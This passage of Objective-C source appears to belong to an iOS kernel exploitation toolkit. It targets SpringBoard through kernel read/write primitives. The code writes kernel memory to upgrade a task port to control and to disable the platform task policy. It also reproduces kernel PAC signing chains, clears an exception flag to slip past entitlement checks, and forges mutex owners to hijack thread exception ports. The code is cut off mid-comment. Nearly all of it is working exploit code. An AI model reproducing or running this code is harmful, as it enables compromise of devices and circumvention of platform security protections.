                                           &initialIdentity);
    if (!targetStillSame) {
        RCLog(logger,
            @"RC DUO SIGNAL_CALL target_gone=1 pid=%d procinfo=%d errno=%d status=%u flags=0x%x name=%@ stale_restore_skipped=1",
            targetPID, finalIdentityRead, finalIdentityError,
            finalIdentity.status, finalIdentity.flags,
            RCProcessIdentityName(&finalIdentity));
        writtenFields = 0;
        armed = NO;
        operationError = RCError(157,
            @"SpringBoard exited during the signal delivery window");
        goto cleanup;
    }
    safeToRestore = YES;
    for (int index = RCSignalFieldCount - 1; index >= 0; --index) {
        if (!RCWriteSavedStateWord(fieldAddress[index], originalField[index],
                                   &operationError,
                                   [NSString stringWithFormat:
                                       @"signal call restore field %d",
                                       index])) goto cleanup;
    }
    writtenFields = 0;
    armed = NO;
    restored = YES;
    RCLog(logger,
        @"RC DUO SIGNAL_CALL restored=1 pid=%d same_identity=1 start=%llu.%06llu fields=%d",
        targetPID, finalIdentity.startSeconds,
        finalIdentity.startMicroseconds, RCSignalFieldCount);

cleanup:
    if (signerPrepared) RCDestroyPACSigner(&signer);
    if (localActionInstalled)
        (void)sigaction(callSignal, &oldLocalAction, NULL);
    if (writtenFields && (!armed || safeToRestore)) {
        BOOL rollbackComplete = YES;
        for (int index = (int)writtenFields - 1; index >= 0; --index) {
            if (!RCWriteSavedStateWord(fieldAddress[index],
                                       originalField[index], NULL,
                                       @"signal call rollback")) {
                rollbackComplete = NO;
            }
        }
        if (rollbackComplete) writtenFields = 0;
    }
    if (sessionOpen) {
        int endStatus = krw_kread_bulk_session_end();
        if (endStatus != KRWStatusOK && !operationError) {
            operationError = RCError(endStatus, [NSString stringWithFormat:
                @"signal call bulk cleanup failed: %@",
                krw_last_error().length ? krw_last_error() : @"unknown"]);
        }
    }
    passed = restored && writtenFields == 0 && !operationError;
    if (passed) RCLog(logger,
        @"RC DUO SIGNAL_CALL result=PASS pid=%d target_key_distinct=1 restored=1",
        targetPID);
    if (!passed && error) *error = operationError ?: RCError(158,
        @"signal call probe failed");
    return passed;
}

/* Mirror the exact ml_sign_thread_state chain at 0xfffffe000ab85858.
 * The raw PACGA encoding is `pacga x16, x16, x17`. The kernel sequence and
 * bytes were checked in the iPhone19,4 / 24A94425 full-fileset IDA database:
 * 0xfffffe000ab85868 11ec7cd3 through
 * 0xfffffe000ab858a4 019400f9. */
static uint64_t RCLocalPACGA(uint64_t value, uint64_t modifier) {
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0x9ad13210\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static uint64_t RCComputeThreadStateJOPHash(
    const RCDuoJOPHashInputs *inputs) {
    uint64_t cpsr = inputs->cpsr;
    if ((cpsr & UINT64_C(0xc)) == 0)
        cpsr &= ~UINT64_C(0x20000000);

    uint64_t chain = RCLocalPACGA(
        (inputs->savedState << 4) | UINT64_C(2), inputs->pc);
    uint64_t binding = inputs->pc << 2;
    binding = (binding & ~UINT64_C(3)) | ((cpsr >> 2) & 3);
    binding = (binding << 3) | UINT64_C(2);

    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, cpsr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->lr);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    chain = RCLocalPACGA(chain, inputs->x16);
    chain = (chain & UINT64_C(0xffffffff00000000)) |
        (binding & UINT64_C(0xffffffff));
    return RCLocalPACGA(chain, inputs->x17);
}

BOOL krw_duo_pac_self_test(uint64_t *signedValue, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall PAC self-test requires an exact supported x1 build");
        return NO;
    }
    uint64_t value = UINT64_C(0x401);
    uint64_t signedPointer = RCLocalPACIA(
        value, UINT64_C(0x7481000000000000));
    if (signedValue) *signedValue = signedPointer;
    if ((signedPointer & kDuoUserVAMask) == value &&
        signedPointer != value) return YES;
    if (error) *error = RCError(69, [NSString stringWithFormat:
        @"PACIA produced no signature in this process: 0x%016llx",
        signedPointer]);
    return NO;
}

BOOL krw_duo_port_probe(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported()) {
        if (error) *error = RCError(1,
            @"RemoteCall port probe requires an exact supported x1 build");
        return NO;
    }
    if (!krw_is_ready()) {
        if (error) *error = RCError(2, @"KRW is not initialized");
        return NO;
    }
    KRWInfo info = krw_info();
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead)) {
        if (error) *error = RCError(3, @"mapped kernel read unavailable");
        return NO;
    }
    pid_t pid = RCTargetPIDFromArguments();
    if (pid < 0) {
        if (error) *error = RCError(27,
            @"missing or invalid --rc-target-pid argument");
        return NO;
    }
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t proc = 0, thread = 0, rawPort = 0, rawKobject = 0;
    uint32_t bits = 0;
    if (!RCResolveProcByPID(pid, info.kernelSlide, &proc, error)) return NO;
    char name[17] = {0};
    if (!RCRead(proc + o->proc_name, name, sizeof(name) - 1, error,
                @"target proc name")) return NO;
    if (strcmp(name, "SpringBoard") != 0) {
        if (error) *error = RCError(40,
            @"target PID does not resolve to SpringBoard");
        return NO;
    }
    uint64_t task = proc + o->proc_task;
    if (!RCReadPointer(task + o->task_threads, &thread, error,
                       @"target first thread") ||
        !RCRead64(thread + o->thread_control_port, &rawPort, error,
                  @"target thread control port")) return NO;
    if (!rawPort) {
        if (error) *error = RCError(70,
            @"target first thread has no control port");
        return NO;
    }
    uint64_t port = RCPointerForAccess(rawPort);
    if (!RCIsKernelPointer(port) ||
        !RCRead32(port, &bits, error, @"target port io_bits") ||
        !RCRead64(port + o->ipc_port_kobject, &rawKobject, error,
                  @"target port ip_kobject")) return NO;
    uint64_t kobject = RCPointerForAccess(rawKobject);
    RCLog(logger,
          @"RC DUO PORT_PROBE pid=%d thread=0x%016llx port=0x%016llx bits=0x%08x kobject=0x%016llx",
          pid, thread, port, bits, kobject);
    if ((bits & 0xffU) != 13 || !(bits & 0x700U) ||
        kobject != thread) {
        if (error) *error = RCError(71,
            @"target thread control port did not match its kernel object");
        return NO;
    }
    return YES;
}

static BOOL RCReadPortEntry(uint64_t task, mach_port_t name,
                            uint64_t *entryOut, uint64_t *rawPortOut,
                            NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t space = 0, rawTable = 0;
    if (!MACH_PORT_VALID(name) ||
        !RCReadPointer(task + o->task_itk_space, &space, error,
                       @"task.itk_space") ||
        !RCRead64(space + o->ipc_space_table, &rawTable, error,
                  @"ipc_space.is_table")) return NO;
    uint64_t table = RCDecodeSMRPointer(rawTable);
    if (!RCIsKernelPointer(table)) {
        if (error) *error = RCError(28, @"invalid decoded IPC table");
        return NO;
    }
    uint64_t entry = table + ((uint64_t)name >> 8) * o->ipc_entry_size;
    uint32_t bits = 0;
    uint64_t rawPort = 0;
    if (!RCRead64(entry + o->ipc_entry_object, &rawPort, error,
                  @"ipc_entry.ie_object") ||
        !RCRead32(entry + 8, &bits, error, @"ipc_entry.ie_bits")) {
        return NO;
    }
    if (!(bits & UINT32_C(0x10000)) ||
        !RCIsKernelPointer(RCPointerForAccess(rawPort))) {
        if (error) *error = RCError(72,
            @"IPC entry was not a live send right to a kernel port");
        return NO;
    }
    *entryOut = entry;
    *rawPortOut = rawPort;
    return YES;
}

static BOOL RCUpgradeTaskPortToControl(
    uint64_t selfTask, uint64_t targetTask, mach_port_t targetName,
    uint64_t *wordAddressOut, uint64_t *originalWordOut,
    BOOL *mutatedOut, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (wordAddressOut) *wordAddressOut = 0;
    if (originalWordOut) *originalWordOut = 0;
    if (mutatedOut) *mutatedOut = NO;

    uint64_t selfEntry = 0, targetEntry = 0;
    uint64_t rawSelfPort = 0, rawTargetPort = 0;
    uint64_t selfWord = 0, targetWord = 0;
    uint64_t rawSelfKobject = 0, rawTargetKobject = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port type snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK =
        RCReadPortEntry(selfTask, mach_task_self(), &selfEntry,
                        &rawSelfPort, &operationError) &&
        RCReadPortEntry(selfTask, targetName, &targetEntry,
                        &rawTargetPort, &operationError);
    uint64_t selfPort = RCPointerForAccess(rawSelfPort);
    uint64_t targetPort = RCPointerForAccess(rawTargetPort);
    if (readOK) {
        readOK = RCIsKernelPointer(selfPort) &&
            RCIsKernelPointer(targetPort) && !(selfPort & 7) &&
            !(targetPort & 7);
        if (!readOK) {
            operationError = RCError(122,
                @"task-port snapshot contained an invalid port object");
        }
    }
    if (readOK) {
        readOK =
            RCRead64(selfPort, &selfWord, &operationError,
                     @"self task port io_bits") &&
            RCRead64(selfPort + o->ipc_port_kobject, &rawSelfKobject,
                     &operationError, @"self task port ip_kobject") &&
            RCRead64(targetPort, &targetWord, &operationError,
                     @"target task port io_bits") &&
            RCRead64(targetPort + o->ipc_port_kobject,
                     &rawTargetKobject, &operationError,
                     @"target task port ip_kobject");
    }
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task-port type snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(123,
            @"task-port type snapshot failed");
        return NO;
    }

    uint64_t selfKobject = RCPointerForAccess(rawSelfKobject);
    uint64_t targetKobject = RCPointerForAccess(rawTargetKobject);
    uint8_t selfType = (uint8_t)selfWord;
    uint8_t targetType = (uint8_t)targetWord;
    RCLog(logger,
        @"RC DUO TASK_PORT type_snapshot self_entry=0x%016llx self_port=0x%016llx self_type=%u self_kobject=0x%016llx target_entry=0x%016llx target_port=0x%016llx target_type=%u target_kobject=0x%016llx",
        selfEntry, selfPort, selfType, selfKobject, targetEntry,
        targetPort, targetType, targetKobject);
    if (selfType != 17 || selfKobject != selfTask ||
        targetKobject != targetTask ||
        (targetType != 17 && targetType != 18 && targetType != 19 &&
         targetType != 20)) {
        if (error) *error = RCError(124,
            @"task-port object identity or kobject type did not match");
        return NO;
    }
    if (targetType == 17) {
        RCLog(logger,
            @"RC DUO TASK_PORT type_upgrade skipped=already-control");
        return YES;
    }

    uint64_t upgradedWord = (targetWord & ~UINT64_C(0xff)) |
        UINT64_C(17);
    if (wordAddressOut) *wordAddressOut = targetPort;
    if (originalWordOut) *originalWordOut = targetWord;
    if (!RCWrite64(targetPort, upgradedWord, &operationError,
                   @"task-port inspect-to-control type")) {
        if (error) *error = operationError;
        return NO;
    }
    if (mutatedOut) *mutatedOut = YES;
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"task-port-type-upgrade")) {
        if (error) *error = operationError;
        return NO;
    }

    uint64_t readback = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task-port type readback")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readbackOK = RCRead64(targetPort, &readback, &operationError,
                               @"task-port upgraded io_bits");
    endError = nil;
    ended = RCReadSessionEnd(&endError, @"task-port type readback");
    if (!ended && !operationError) operationError = endError;
    RCLog(logger,
        @"RC DUO TASK_PORT type_upgrade address=0x%016llx original=0x%016llx upgraded=0x%016llx readback=0x%016llx from=%u to=%u",
        targetPort, targetWord, upgradedWord, readback, targetType,
        (unsigned)(uint8_t)readback);
    if (!readbackOK || !ended || readback != upgradedWord) {
        if (error) *error = operationError ?: RCError(125,
            @"task-port control type did not verify");
        return NO;
    }
    return YES;
}

static BOOL RCDisablePlatformTaskPolicy(
    uint64_t slide, uint64_t *wordAddressOut,
    uint64_t *originalWordOut, BOOL *mutatedOut,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (wordAddressOut) *wordAddressOut = 0;
    if (originalWordOut) *originalWordOut = 0;
    if (mutatedOut) *mutatedOut = NO;

    if (o->platform_task_policy == 0) {
        RCLog(logger,
            @"RC DUO TASK_PORT policy_bypass skipped=unresolved");
        return YES;
    }

    uint64_t policy = 0;
    NSError *operationError = nil;
    if (!RCReadSessionBegin(&operationError,
                            @"task policy snapshot")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readOK = RCReadPointer(
        o->platform_task_policy + slide, &policy, &operationError,
        @"platform task policy pointer");
    uint64_t wordAddress = policy & ~UINT64_C(7);
    unsigned shift = (unsigned)(policy & 7) * 8U;
    uint64_t policyBit = UINT64_C(1) << shift;
    uint64_t originalWord = 0;
    if (readOK) {
        readOK = RCRead64(wordAddress, &originalWord, &operationError,
                          @"platform task policy word");
    }
    NSError *endError = nil;
    BOOL ended = RCReadSessionEnd(&endError, @"task policy snapshot");
    if (!ended && !operationError) operationError = endError;
    if (!readOK || !ended) {
        if (error) *error = operationError ?: RCError(126,
            @"task policy snapshot failed");
        return NO;
    }

    RCLog(logger,
        @"RC DUO TASK_PORT policy_snapshot pointer=0x%016llx word_address=0x%016llx word=0x%016llx bit=0x%016llx",
        policy, wordAddress, originalWord, policyBit);
    if (originalWord & policyBit) {
        RCLog(logger,
            @"RC DUO TASK_PORT policy_bypass skipped=already-disabled");
        return YES;
    }

    uint64_t bypassWord = originalWord | policyBit;
    if (wordAddressOut) *wordAddressOut = wordAddress;
    if (originalWordOut) *originalWordOut = originalWord;
    if (!RCWrite64(wordAddress, bypassWord, &operationError,
                   @"platform task policy bypass")) {
        if (error) *error = operationError;
        return NO;
    }
    if (mutatedOut) *mutatedOut = YES;
    if (!RCQuiesceTransport(180000, logger, &operationError,
                            @"platform-task-policy-bypass")) {
        if (error) *error = operationError;
        return NO;
    }

    uint64_t readback = 0;
    if (!RCReadSessionBegin(&operationError,
                            @"task policy readback")) {
        if (error) *error = operationError;
        return NO;
    }
    BOOL readbackOK = RCRead64(wordAddress, &readback, &operationError,
                               @"platform task policy readback");
    endError = nil;
    ended = RCReadSessionEnd(&endError, @"task policy readback");
    if (!ended && !operationError) operationError = endError;
    RCLog(logger,
        @"RC DUO TASK_PORT policy_bypass address=0x%016llx original=0x%016llx bypass=0x%016llx readback=0x%016llx",
        wordAddress, originalWord, bypassWord, readback);
    if (!readbackOK || !ended || readback != bypassWord) {
        if (error) *error = operationError ?: RCError(128,
            @"platform task policy bypass did not verify");
        return NO;
    }
    return YES;
}

static uint64_t RCLocalXPACD(uint64_t value) {
    __asm__ volatile("xpacd %0" : "+r"(value));
    return value;
}

static uint64_t RCLocalPACDA(uint64_t value, uint64_t modifier) {
    __asm__ volatile("pacda %0, %1" : "+r"(value) : "r"(modifier));
    return value;
}

BOOL krw_duo_ipc_pac_compare(krw_log_block_t logger, NSError **error) {
    if (!krw_duo_remotecall_milestone_is_supported() || !krw_is_ready()) {
        if (error) *error = RCError(74, @"Duo KRW is not ready");
        return NO;
    }
    KRWInfo info = krw_info();
    if (!(info.capabilities & KRWCapabilityArbitraryMappedRead)) {
        if (error) *error = RCError(3, @"mapped kernel read unavailable");
        return NO;
    }
    uint64_t proc = 0;
    if (!RCResolveProcByPID(getpid(), info.kernelSlide, &proc, error))
        return NO;
    uint64_t task = proc + kKRWDuoRemoteCallOffsetsCurrent.proc_task;
    mach_port_t selfMach = mach_thread_self();
    uint64_t entry = 0, rawPort = 0;
    BOOL found = RCReadPortEntry(task, selfMach, &entry, &rawPort, error);
    if (MACH_PORT_VALID(selfMach))
        mach_port_deallocate(mach_task_self(), selfMach);
    if (!found) return NO;

    // The exact kernel signs ie_object with a modifier formed from the
    // entry address and discriminator 0xF444 (0xfffffe000ab96050), and
    // authenticates it at 0xfffffe000ab98158.
    uint64_t modifier = (entry & UINT64_C(0x0000ffffffffffff)) |
                        UINT64_C(0xf444000000000000);
    uint64_t canonical = RCPointerForAccess(rawPort);
    uint64_t stripped = RCLocalXPACD(rawPort);
    uint64_t signedCanonical = RCLocalPACDA(canonical, modifier);
    uint64_t signedStripped = RCLocalPACDA(stripped, modifier);
    uint64_t control = RCLocalPACDA(UINT64_C(0x401), modifier);
    RCLog(logger,
          @"RC DUO PACDA_COMPARE entry=0x%016llx raw=0x%016llx canonical=0x%016llx xpacd=0x%016llx signed_canonical=0x%016llx signed_xpacd=0x%016llx control=0x%016llx match=%d",
          entry, rawPort, canonical, stripped, signedCanonical,
          signedStripped, control,
          signedCanonical == rawPort || signedStripped == rawPort);
    return YES;
}

static uint64_t RCBlendDiscriminator(uint32_t flags,
                                     uint64_t discriminator);

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread,
                             RCDuoThreadState *state, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t options = 0;
    if (!RCReadSessionBegin(error, @"helper options")) return NO;
    BOOL optionsRead = RCRead64(kernelThread + o->thread_options, &options,
                                error, @"helper thread options");
    NSError *sessionError = nil;
    BOOL sessionEnded = RCReadSessionEnd(&sessionError, @"helper options");
    if (!optionsRead) return NO;
    if (!sessionEnded) {
        if (error) *error = sessionError;
        return NO;
    }
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + o->thread_options, marked, error,
                   @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64,
        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError *restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + o->thread_options, options,
                              &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

/*
 * exception_deliver() marks the target TH_IN_MACH_EXCEPTION before invoking a
 * state-style handler.  On 24A94425, thread_set_state_allowed() applies the
 * cross-process entitlement policy only while that bit is set.  Clearing it
 * immediately before the reply takes the normal no-entitlement exception
 * return path, where XNU authenticates the supplied user pointers and signs
 * the resulting arm_saved_state itself.  exception_deliver() clears the same
 * bit again after the reply, so restoring the pre-exception options qword is
 * also the kernel's eventual steady state.
 *
 * The exact branch was verified in the iPhone19,4 / 24A94425 kernel at
 * 0xfffffe000ac6149c..0xfffffe000ac614a4.  Keep the write last, drain the
 * carrier, and reply immediately; no target state read is needed here.
 */
static BOOL RCPrepareCrossProcessExceptionReply(
    uint64_t kernelThread, uint64_t originalOptions,
    NSString *phase, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (originalOptions & RCThreadInMachException) {
        if (error) *error = RCError(109,
            @"target was already handling a Mach exception before arming");
        return NO;
    }
    if (!RCWrite64(kernelThread + o->thread_options, originalOptions,
                   error, [phase stringByAppendingString:
                       @" TH_IN_MACH_EXCEPTION clear"]) ||
        !RCQuiesceTransport(180000, logger, error,
                            [@"state-reply-" stringByAppendingString:phase])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_REPLY phase=%@ policy=mach-exception-bit-clear options=0x%016llx",
        phase, originalOptions);
    return YES;
}

/*
 * Kolbicz Cyanide's TRO dance, specialized for iPhone19,4 / 24A94425.
 * XNU signs the exception-action pointer for the real thread; we never copy
 * the PAC-bound pointer between thread_ro allocations.
 */
static BOOL RCSetExceptionPortWithTRODance(
    uint64_t selfTask, uint64_t targetTask,
    uint64_t targetThread, uint64_t targetTro, uint32_t targetCtid,
    mach_port_t dummyThreadMach, uint64_t dummyThread, uint64_t dummyTro,
    exception_mask_t masks, mach_port_t exceptionPort,
    exception_behavior_t behavior, thread_state_flavor_t flavor,
    const RCDuoTROPostWakePlan *postWake,
    BOOL *actionsMayBeInstalled, BOOL *dummyMutexSafe,
    BOOL *helperReleased,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    pthread_t helperPthread = NULL;
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t helperThread = 0;
    pthread_t wakePthread = NULL;
    mach_port_t wakeMach = MACH_PORT_NULL;
    uint64_t wakeThread = 0;
    RCDuoMutexWakeContext *wakeContext = NULL;
    uint32_t ownerCtid = 0;
    BOOL helperResumed = NO;
    BOOL wakeThreadReleased = NO;
    BOOL dummyLocked = NO;
    BOOL readSessionOpen = NO;
    BOOL success = NO;

    if (actionsMayBeInstalled) *actionsMayBeInstalled = NO;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    if (helperReleased) *helperReleased = NO;

    void *setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!setPorts) {
        if (error) *error = RCError(47,
            @"missing thread_set_exception_ports symbol");
        goto cleanup;
    }
    atomic_store_explicit(&gRCDuoHelperExited, 0, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperResult, KERN_FAILURE,
                          memory_order_relaxed);
    int createError = pthread_create_suspended_np(
        &helperPthread, NULL, (void *(*)(void *))setPorts, NULL);
    if (createError != 0 || !helperPthread) {
        if (error) *error = RCError(48, [NSString stringWithFormat:
            @"TRO helper pthread_create_suspended_np failed: %d",
            createError]);
        goto cleanup;
    }
    helperMach = pthread_mach_thread_np(helperPthread);
    if (!MACH_PORT_VALID(helperMach) ||
        !RCReadSessionBegin(error, @"TRO helper resolution")) {
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread, error))
        goto cleanup;
    if (!RCReadSessionEnd(error, @"TRO helper resolution")) goto cleanup;
    readSessionOpen = NO;
    uint64_t dummyMutex = 0;

    RCDuoThreadState state = {0};
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(helperMach, ARM_THREAD_STATE64,
        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"TRO helper thread_get_state failed: 0x%x", kr]);
        goto cleanup;
    }
    // arm_thread_state64_set_*_fptr applies the state flag's user
    // diversifier and authenticates the source function pointer before
    // resigning it for the thread state. The old hand-built modifier did
    // neither: run 46 died at the helper PC with CODESIGNING Invalid Page.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    arm_thread_state64_set_pc_fptr(signedState, setPorts);
    arm_thread_state64_set_lr_fptr(signedState,
        (void (*)(void *))RCDuoHelperExitTrampoline);
    memcpy(&state, &signedState, sizeof(state));
    state.x[0] = dummyThreadMach;
    state.x[1] = masks;
    state.x[2] = exceptionPort;
    state.x[3] = behavior;
    state.x[4] = flavor;
    if (!RCSetThreadState(helperMach, helperThread, &state, error)) {
        goto cleanup;
    }
    RCLog(logger, @"RC DUO ARM HELPER prepared=0x%016llx dummy=0x%016llx",
          helperThread, dummyThread);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-helper-call-preflight"]) {
        // Exercise the signed helper invocation without forging a mutex
        // owner. This distinguishes a quick Mach return from a bad stack
        // offset in the later parked-helper test.
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(81, [NSString stringWithFormat:
                @"helper preflight resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        for (unsigned tick = 0; tick < 500; ++tick) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        RCLog(logger,
            @"RC DUO HELPER_CALL_PREFLIGHT exited=%d result=0x%x",
            helperExited, helperResult);
        success = helperExited && helperResult == KERN_SUCCESS;
        if (!success && error) *error = RCError(82,
            @"signed helper call did not return KERN_SUCCESS");
        goto cleanup;
    }
    wakeContext = calloc(1, sizeof(*wakeContext));
    if (!wakeContext) {
        if (error) *error = RCError(49,
            @"could not allocate dedicated mutex wake context");
        goto cleanup;
    }
    wakeContext->dummyThread = dummyThreadMach;
    wakeContext->exceptionPort = exceptionPort;
    int wakeCreateError = pthread_create(
        &wakePthread, NULL, RCDuoMutexWakeThread, wakeContext);
    if (wakeCreateError != 0 || !wakePthread) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dedicated mutex wake pthread_create failed: %d",
            wakeCreateError]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wakeContext->phase,
                                 memory_order_acquire) ==
            RCDuoMutexWakeReady) break;
        usleep(10000);
    }
    wakeMach = atomic_load_explicit(&wakeContext->threadPort,
                                    memory_order_acquire);
    if (!MACH_PORT_VALID(wakeMach) ||
        atomic_load_explicit(&wakeContext->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady ||
        !RCReadSessionBegin(error, @"TRO wake resolution")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, wakeMach, &wakeThread, error) ||
        !RCRead32(wakeThread + o->thread_ctid, &ownerCtid, error,
                  @"dedicated mutex-wake owner ctid") ||
        !RCRead64(dummyThread + o->thread_mutex_lck_mtx_data,
                  &dummyMutex, error, @"initial dummy TRO mutex")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (!RCReadSessionEnd(error, @"TRO wake resolution")) goto cleanup;
    readSessionOpen = NO;
    if (ownerCtid == 0 || ownerCtid >= UINT32_C(0x40000000)) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"wake owner CTID 0x%x does not satisfy max-store ordering",
            ownerCtid]);
        goto cleanup;
    }
    if (dummyMutex != 0) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dummy TRO mutex was not initially clear: 0x%016llx",
            dummyMutex]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO ARM owner=dedicated-wake-thread thread=0x%016llx ctid=0x%x rpc_thread_separated=1",
        wakeThread, ownerCtid);
    // Once the owner field may have changed, no Mach operation may target the
    // dummy until the ownerless handoff has been proved by readback. The
    // dedicated wake owner remains in a syscall-free user loop while the
    // controller receives the worker completion, then that same owner issues
    // the real lock/unlock wake. Run 64 proved that the receiving controller
    // thread itself cannot safely be the forged owner.
    if (dummyMutexSafe) *dummyMutexSafe = NO;
    RCLog(logger,
        @"RC DUO IO phase=owner-store state=begin address=0x%016llx owner=0x%x",
        dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid);
    if (gRCDuoWorkerIO) {
        // The controller may be unable to issue a socket request while its
        // helper owns this lock. Queue every dependent read and write first.
        RCDuoTROPlan plan = {
            .helperThread = helperThread,
            .dummyThread = dummyThread,
            .dummyTro = dummyTro,
            .targetTro = targetTro,
            .masks = masks,
            .dummyMutex = dummyThread + o->thread_mutex_lck_mtx_data,
            .ownerCtid = ownerCtid,
            .behavior = behavior,
            .flavor = flavor,
        };
        if (postWake) plan.postWake = *postWake;
        if (!RCDuoWorkerIOTROBegin(gRCDuoWorkerIO, &plan, error))
            goto cleanup;
        RCLog(logger, @"RC DUO IO phase=owner-store state=done mode=queued-worker");
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(50, [NSString stringWithFormat:
                @"TRO helper thread_resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        RCLog(logger, @"RC DUO ARM helper_resumed=1");
        RCDuoTROResult workerResult = {0};
        RCLog(logger, @"RC DUO ARM worker_finish state=begin");
        BOOL scriptPassed = RCDuoWorkerIOTROFinish(
            gRCDuoWorkerIO, &workerResult, error);
        BOOL ownerless = (workerResult.flags & RCDuoTROResultOwnerless) != 0;
        BOOL quiesced = (workerResult.flags & RCDuoTROResultQuiesced) != 0;
        if (!ownerless || !quiesced) goto cleanup;
        if (dummyMutexSafe) *dummyMutexSafe = YES;
        if (actionsMayBeInstalled)
            *actionsMayBeInstalled =
                (workerResult.flags & RCDuoTROResultRetargetAttempted) != 0;
        RCLog(logger,
            @"RC DUO ARM method=queued-worker-tro script_pass=%d flags=0x%x sp=0x%016llx slot=0x%016llx mask=0x%016llx port=0x%x",
            scriptPassed, workerResult.flags,
            workerResult.kernelSP, workerResult.troSlot,
            workerResult.savedMask, exceptionPort);
        // Waking the dummy also releases a helper whose stack signature did
        // not match. Its exception action then stays on the owned dummy. The
        // dedicated thread must perform this operation because it is also the
        // forged owner recorded as the turnstile inheritor.
        if (!RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            if (dummyMutexSafe) *dummyMutexSafe = NO;
            goto cleanup;
        }
        unsigned waitTicks = 0;
        unsigned wakeRetries = 0;
        for (; waitTicks < 800; ++waitTicks) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            /* The exact ownerless store can land just before the blocked
             * helper finishes enqueuing on the mutex.  A successful first
             * zero-mask call then has no waiter to wake.  Once ownerless and
             * quiesced are proved above, repeat the same ordinary kernel
             * lock/unlock at one-second boundaries.  The retry must run on
             * the forged-owner dedicated thread (the turnstile inheritor),
             * not on this controller thread.  Never trigger the target AST
